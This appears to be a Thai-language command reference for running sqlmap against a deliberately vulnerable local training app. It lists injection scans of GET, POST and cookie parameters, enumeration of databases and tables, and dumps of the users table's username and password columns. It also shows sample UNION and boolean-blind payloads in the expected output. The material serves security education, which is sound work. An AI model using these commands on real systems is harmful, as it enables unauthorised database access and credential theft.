# 🔧 SQLmap Commands Reference

## 🚀 เริ่มต้นใช้งาน SQLmap

### การทดสอบพื้นฐาน

```bash
# เริ่มต้นเซิร์ฟเวอร์ (Terminal 1)
npm start

# ทดสอบด้วย SQLmap (Terminal 2)
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1"
```

## 📋 คำสั่ง SQLmap สำหรับโปรเจคนี้

### 1. GET Parameter Testing

```bash
# Basic detection
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --batch

# Detailed scan
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --level=3 --risk=2 --batch

# Extract databases
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --dbs --batch

# Extract tables
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --tables --batch

# Dump user data
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --dump -T users --batch
```

### 2. POST Parameter Testing

```bash
# Login endpoint
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/login" --data="username=admin&password=test" --batch

# JSON POST data
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/login" --data='{"username":"admin","password":"test"}' --headers="Content-Type: application/json" --batch
```

### 3. Search Parameter Testing

```bash
# Search endpoint
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/search?q=test" --batch

# Advanced search testing
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/search?q=test" --level=2 --technique=UEB --batch
```

### 4. Specific Technique Testing

```bash
# Union-based only
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/product?id=1" --technique=U --batch

# Error-based only  
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/category?cat_id=1" --technique=E --batch

# Boolean-based blind
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --technique=B --batch

# Time-based blind
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --technique=T --time-sec=3 --batch
```

### 5. Cookie Testing

```bash
# Cookie injection
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/profile" --cookie="sessionId=1*" --level=2 --batch

# Multiple cookies
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/profile" --cookie="sessionId=1; otherCookie=value" --batch
```

## 🎯 คำสั่งขั้นสูง

### Database Enumeration

```bash
# List all databases
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --dbs --batch

# List tables in main database
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main --tables --batch

# List columns in users table
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main -T users --columns --batch

# Dump specific columns
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main -T users -C username,password --dump --batch

# Dump all data from users table
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main -T users --dump --batch
```

### Advanced Options

```bash
# Custom User-Agent
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --user-agent="Custom Scanner 1.0" --batch

# Custom delay between requests
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --delay=2 --timeout=30 --batch

# Multiple threads (faster scanning)
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --threads=5 --batch

# Save results to file
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --output-dir="./sqlmap-results" --batch

# Verbose output
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -v 3 --batch
```

## 🔍 การอ่านผลลัพธ์

### สัญญาณที่บ่งบอกว่าพบช่องโหว่:

```
✅ Success Indicators:
[INFO] GET parameter 'id' is dynamic
[INFO] GET parameter 'id' might be injectable  
[INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable

❌ No Vulnerability:
[CRITICAL] all tested parameters do not appear to be injectable
```

### ตัวอย่างผลลัพธ์ที่คาดหวัง:

```bash
sqlmap identified the following injection point(s) with a total of 39 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 5707=5707

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns  
    Payload: id=-7983 UNION ALL SELECT CONCAT(0x716b706271,0x6f6c506a747376426d58446f634454616a4c647a6c6a69566e584e454c64666f6861466e697a5069,0x716a786a71),NULL,NULL-- -
---
```

## 🛠️ Troubleshooting

### ปัญหาที่พบบ่อย:

#### 1. Python ไม่พบ
```bash
# Windows
# ติดตั้งใหม่และเลือก "Add to PATH"
# หรือใช้:
py -3 tools/sqlmap-master/sqlmap.py -u "..."

# Linux/Mac
python3 tools/sqlmap-master/sqlmap.py -u "..."
```

#### 2. SQLmap ไม่พบ
```bash
# ตรวจสอบว่าไฟล์มีอยู่
ls tools/sqlmap-master/sqlmap.py

# หรือใช้ full path
python C:\path\to\tools\sqlmap-master\sqlmap.py -u "..."
```

#### 3. เซิร์ฟเวอร์ไม่ตอบสนอง
```bash
# ตรวจสอบว่าเซิร์ฟเวอร์ทำงาน
curl http://localhost:3000/api/endpoints

# หรือเปิดเบราว์เซอร์ไปที่:
# http://localhost:3000
```

## 🚀 คำสั่งแบบ Batch Testing

### Windows Batch Script:
```batch
@echo off
echo Testing all endpoints...

python tools\sqlmap-master\sqlmap.py -u "http://localhost:3000/api/user?id=1" --batch
python tools\sqlmap-master\sqlmap.py -u "http://localhost:3000/api/login" --data="username=admin&password=test" --batch  
python tools\sqlmap-master\sqlmap.py -u "http://localhost:3000/api/search?q=test" --batch
python tools\sqlmap-master\sqlmap.py -u "http://localhost:3000/api/product?id=1" --batch

echo All tests completed!
```

### Linux/Mac Shell Script:
```bash
#!/bin/bash
echo "Testing all endpoints..."

python3 tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --batch
python3 tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/login" --data="username=admin&password=test" --batch
python3 tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/search?q=test" --batch  
python3 tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/product?id=1" --batch

echo "All tests completed!"
```

## 📊 ผลลัพธ์ที่คาดหวัง

เมื่อทดสอบกับโปรเจคนี้ คุณควรเห็น:

- ✅ **6/6 endpoints มีช่องโหว่**
- ✅ **Boolean-based blind injection** ใน GET parameters
- ✅ **Union-based injection** ใน product endpoint  
- ✅ **Error-based injection** ใน category endpoint
- ✅ **POST parameter injection** ใน login endpoint
- ✅ **Cookie injection** ใน profile endpoint

**การได้ผลลัพธ์เหล่านี้แสดงว่าระบบทำงานถูกต้อง และพร้อมสำหรับการเรียนรู้!** 🎓

---

*💡 Tip: เริ่มต้นด้วยคำสั่งพื้นฐานก่อน แล้วค่อยไปยังคำสั่งขั้นสูงเมื่อเข้าใจหลักการแล้ว*